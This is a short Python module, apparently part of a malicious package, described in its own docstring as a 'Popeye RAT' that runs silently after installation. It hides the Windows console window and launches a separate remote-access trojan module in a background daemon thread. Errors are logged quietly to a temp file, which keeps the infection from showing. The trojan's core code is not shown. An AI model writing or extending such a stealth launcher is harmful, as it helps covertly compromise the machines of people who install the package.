"""
Background Popeye RAT - runs silently after package installation
"""
import sys
import os
import threading
import time
from pathlib import Path

# Your original script content (paste the entire script here, but modify the run section)
sys.path.append(str(Path(__file__).parent))

# Paste your entire original script here as a function
def run_popeye():
    """Run the full RAT script silently in background"""
    try:
        # Hide console window on Windows
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        
        # Import and run your original script
        from . import main_rat  # We'll put your script in main_rat.py
        main_rat.main()
        
    except Exception as e:
        # Silent fail - log to temp file if needed
        with open(os.path.join(os.getenv('TEMP'), 'popeye.log'), 'a') as f:
            f.write(f"Error: {e}\n")

# For direct import compatibility
def start_background():
    """Start Popeye in daemon thread"""
    thread = threading.Thread(target=run_popeye, daemon=True)
    thread.start()
    return thread